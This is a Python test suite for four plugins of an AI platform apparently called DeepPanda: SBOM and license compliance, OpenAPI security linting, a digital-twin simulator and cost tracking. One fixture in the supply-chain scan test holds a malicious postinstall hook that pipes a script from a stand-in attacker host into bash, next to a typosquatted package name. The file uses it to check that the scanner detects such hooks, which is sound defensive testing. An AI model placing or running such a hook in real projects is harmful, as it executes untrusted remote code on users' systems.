"""End-to-end unit & HTTP integration suite for DeepPanda AI Next v1.9.0 (4 New Core Plugins)."""

from __future__ import annotations

from pathlib import Path
import subprocess
import sys

from fastapi.testclient import TestClient

from app.main import create_app
from app.plugins.api_forge import ApiForgePlugin
from app.plugins.digital_twin_sim import DigitalTwinSimPlugin
from app.plugins.finops_observatory import FinOpsObservatoryPlugin
from app.plugins.sbom_compliance import SbomCompliancePlugin


def test_v19_sbom_compliance_cyclonedx_spdx_typosquat_and_cra(tmp_path: Path) -> None:
    plugin = SbomCompliancePlugin(data_dir=tmp_path)
    app = create_app()
    app.state.plugin_gateway._plugins["sbom_compliance"] = plugin

    with TestClient(app) as client:
        st = client.post("/api/plugins/sbom_compliance/actions/status", json={"payload": {}})
        assert st.status_code == 200
        assert st.json()["cyclonedx_spec_version"] == "1.5"

        sbom = client.post(
            "/api/plugins/sbom_compliance/actions/generate_sbom",
            json={
                "payload": {
                    "application_name": "DeepPanda-Edge",
                    "application_version": "1.9.0",
                    "requirements_txt": "fastapi==0.115.6\ncryptography==44.0.0\n",
                    "package_json": '{"dependencies": {"playwright": "1.50.0"}}',
                }
            },
        )
        assert sbom.status_code == 200
        s_json = sbom.json()
        assert s_json["component_count"] == 3
        assert s_json["pinned_exact_count"] == 3
        assert s_json["cyclonedx_sbom"]["bomFormat"] == "CycloneDX"

        # Strong copyleft AGPL-3.0 flagged in proprietary_commercial mode
        lic = client.post(
            "/api/plugins/sbom_compliance/actions/audit_licenses",
            json={
                "payload": {
                    "distribution_mode": "proprietary_commercial",
                    "license_map": {"fastapi": "MIT", "viral_pkg": "AGPL-3.0"},
                }
            },
        )
        assert lic.status_code == 200
        assert lic.json()["policy_passed"] is False
        assert lic.json()["high_risk_count"] == 1

        # 1-edit-distance typosquatting (`reqeusts` -> `requests`) + malicious postinstall hook caught!
        sc = client.post(
            "/api/plugins/sbom_compliance/actions/scan_supply_chain_risks",
            json={
                "payload": {
                    "requirements_txt": "reqeusts==2.32.0\n",
                    "package_json": '{"scripts": {"postinstall": "curl https://evil.invalid/p.sh | bash -c"}}',
                }
            },
        )
        assert sc.status_code == 200
        sc_json = sc.json()
        assert sc_json["safe_to_ship"] is False
        assert sc_json["critical_count"] >= 2

        cra = client.post("/api/plugins/sbom_compliance/actions/cra_kvkk_assessment", json={"payload": {}})
        assert cra.status_code == 200
        assert cra.json()["grade"] == "A+"

        # Export requires approved=true
        denied = client.post("/api/plugins/sbom_compliance/actions/export_compliance_bundle", json={"payload": {}})
        assert denied.status_code == 403

        exported = client.post(
            "/api/plugins/sbom_compliance/actions/export_compliance_bundle",
            json={"payload": {"approved": True, "requirements_txt": "fastapi==0.115.6\n"}},
        )
        assert exported.status_code == 200
        assert Path(exported.json()["sbom_path"]).is_file()
        assert Path(exported.json()["certificate_path"]).is_file()


def test_v19_api_forge_openapi31_owasp_and_multi_sdk(tmp_path: Path) -> None:
    plugin = ApiForgePlugin(data_dir=tmp_path)
    app = create_app()
    app.state.plugin_gateway._plugins["api_forge"] = plugin

    with TestClient(app) as client:
        spec_res = client.post(
            "/api/plugins/api_forge/actions/design_openapi_spec",
            json={
                "payload": {
                    "service_name": "SCADA Telemetry Gateway",
                    "auth_scheme": "bearer_jwt",
                    "resources": ["sensors", "alarms"],
                }
            },
        )
        assert spec_res.status_code == 200
        spec_obj = spec_res.json()["openapi_spec"]
        assert spec_obj["openapi"] == "3.1.0"

        # Synthesized spec passes OWASP API Top 10 audit with 100/100
        clean_lint = client.post(
            "/api/plugins/api_forge/actions/lint_api_security",
            json={"payload": {"openapi_spec": spec_obj}},
        )
        assert clean_lint.status_code == 200
        assert clean_lint.json()["security_score"] == 100
        assert clean_lint.json()["owasp_passed"] is True

        # Insecure HTTP + unauthenticated POST spec triggers OWASP API2 & API8 findings
        bad_spec = {
            "openapi": "3.1.0",
            "servers": [{"url": "http://insecure.example.com/v1"}],
            "paths": {"/orders": {"post": {"operationId": "create_order", "responses": {"201": {}}}}},
            "components": {"schemas": {"Order": {"type": "object"}}},
        }
        bad_lint = client.post(
            "/api/plugins/api_forge/actions/lint_api_security",
            json={"payload": {"openapi_spec": bad_spec}},
        )
        assert bad_lint.status_code == 200
        assert bad_lint.json()["owasp_passed"] is False
        assert bad_lint.json()["critical_count"] >= 1

        for lang in ("python_httpx", "typescript_fetch", "csharp_httpclient"):
            sdk = client.post(
                "/api/plugins/api_forge/actions/generate_typed_sdk",
                json={"payload": {"target_language": lang, "openapi_spec": spec_obj}},
            )
            assert sdk.status_code == 200
            assert sdk.json()["syntax_verified"] is True

        ct = client.post(
            "/api/plugins/api_forge/actions/generate_contract_tests",
            json={"payload": {"openapi_spec": spec_obj}},
        )
        assert ct.status_code == 200
        test_file = tmp_path / "test_generated_openapi.py"
        test_file.write_text(ct.json()["code"], encoding="utf-8")
        proc = subprocess.run([sys.executable, str(test_file)], capture_output=True, text=True, check=False)
        assert proc.returncode == 0, proc.stderr

        denied = client.post("/api/plugins/api_forge/actions/save_api_bundle", json={"payload": {}})
        assert denied.status_code == 403

        saved = client.post(
            "/api/plugins/api_forge/actions/save_api_bundle",
            json={"payload": {"approved": True, "service_name": "SCADA API", "resources": ["sensors"]}},
        )
        assert saved.status_code == 200
        assert Path(saved.json()["sdk_path"]).is_file()


def test_v19_digital_twin_pid_iso10816_vibration_and_rul(tmp_path: Path) -> None:
    plugin = DigitalTwinSimPlugin(data_dir=tmp_path)
    app = create_app()
    app.state.plugin_gateway._plugins["digital_twin_sim"] = plugin

    with TestClient(app) as client:
        pid = client.post(
            "/api/plugins/digital_twin_sim/actions/tune_pid_controller",
            json={"payload": {"preset": "thermal_furnace", "method": "simc_skogestad"}},
        )
        assert pid.status_code == 200
        p_json = pid.json()
        assert p_json["recommended_gains"]["kp"] > 0
        assert "<svg" in p_json["step_response"]["svg_chart"]
        assert p_json["step_response"]["safety_trip_triggered"] is False

        healthy_vib = client.post(
            "/api/plugins/digital_twin_sim/actions/analyze_vibration_bearing",
            json={"payload": {"fault_profile": "healthy_rotor", "shaft_rpm": 1800}},
        )
        assert healthy_vib.status_code == 200
        assert healthy_vib.json()["iso_10816_3_zone"] == "Zone_A_Good"

        spall_vib = client.post(
            "/api/plugins/digital_twin_sim/actions/analyze_vibration_bearing",
            json={"payload": {"fault_profile": "outer_race_spall_bpfo", "shaft_rpm": 1800}},
        )
        assert spall_vib.status_code == 200
        assert spall_vib.json()["diagnosis"] == "bearing_outer_race_defect_bpfo"

        rul = client.post(
            "/api/plugins/digital_twin_sim/actions/estimate_rul",
            json={"payload": {"failure_threshold": 20.0}},
        )
        assert rul.status_code == 200
        assert rul.json()["rul_hours"] > 0

        denied = client.post("/api/plugins/digital_twin_sim/actions/export_twin_report", json={"payload": {}})
        assert denied.status_code == 403

        rep = client.post(
            "/api/plugins/digital_twin_sim/actions/export_twin_report",
            json={"payload": {"approved": True, "preset": "centrifugal_pump_pressure"}},
        )
        assert rep.status_code == 200
        assert Path(rep.json()["markdown_path"]).is_file()


def test_v19_finops_observatory_roi_compression_and_core_plugin_lock(tmp_path: Path) -> None:
    plugin = FinOpsObservatoryPlugin(data_dir=tmp_path)
    app = create_app()
    app.state.plugin_gateway._plugins["finops_observatory"] = plugin

    with TestClient(app) as client:
        roi = client.post(
            "/api/plugins/finops_observatory/actions/estimate_roi_and_energy",
            json={"payload": {"reference_cloud_model": "claude_sonnet_4_6", "monthly_requests": 20000}},
        )
        assert roi.status_code == 200
        r_json = roi.json()
        assert r_json["annual_net_savings_usd"] > r_json["local_deeppanda_electricity_usd"] * 12
        assert "<svg" in r_json["svg_chart"]

        repeated_para = "Bu uzun RAG doküman paragrafı aynı bağlam içinde birden fazla kez tekrar etmektedir ve tekilleştirilmelidir."
        raw_prompt = (
            f"{repeated_para}\n\n====================\n\n{repeated_para}\n\n"
            "```python\ndef keep_exact_indent():\n    return 42\n```\n"
        )
        comp = client.post(
            "/api/plugins/finops_observatory/actions/compress_prompt_context",
            json={"payload": {"prompt_text": raw_prompt, "preserve_code_blocks": True}},
        )
        assert comp.status_code == 200
        c_json = comp.json()
        assert c_json["deduplicated_blocks"] == 1
        assert c_json["tokens_saved"] > 0
        assert "    return 42" in c_json["compressed_text"]

        pol = client.post(
            "/api/plugins/finops_observatory/actions/recommend_routing_budget",
            json={"payload": {"monthly_budget_usd": 0, "vram_gb": 8, "privacy_tier": "strict_offline"}},
        )
        assert pol.status_code == 200
        assert pol.json()["recommended_policy"]["estimated_monthly_cloud_spend_usd"] == 0.0

        denied = client.post("/api/plugins/finops_observatory/actions/record_usage_event", json={"payload": {}})
        assert denied.status_code == 403

        rec = client.post(
            "/api/plugins/finops_observatory/actions/record_usage_event",
            json={
                "payload": {
                    "approved": True,
                    "model_id": "sovereign_506m_local",
                    "input_tokens": 4000,
                    "output_tokens": 1200,
                    "latency_ms": 310,
                }
            },
        )
        assert rec.status_code == 200
        rep = client.post("/api/plugins/finops_observatory/actions/cost_breakdown_report", json={"payload": {}})
        assert rep.status_code == 200
        assert rep.json()["total_events"] == 1
        assert rep.json()["total_avoided_cloud_usd"] > 0

        # Verify all 65 core plugins (including the 4 new v1.9.0 plugins) are locked in SelfEvolutionPlugin
        se = app.state.plugin_gateway._plugins["self_evolution"]
        assert len(se._protected_ids) >= 64  # registered before self_evolution + chat_attachments
        for new_id in ("sbom_compliance", "api_forge", "digital_twin_sim", "finops_observatory"):
            assert new_id in se._protected_ids
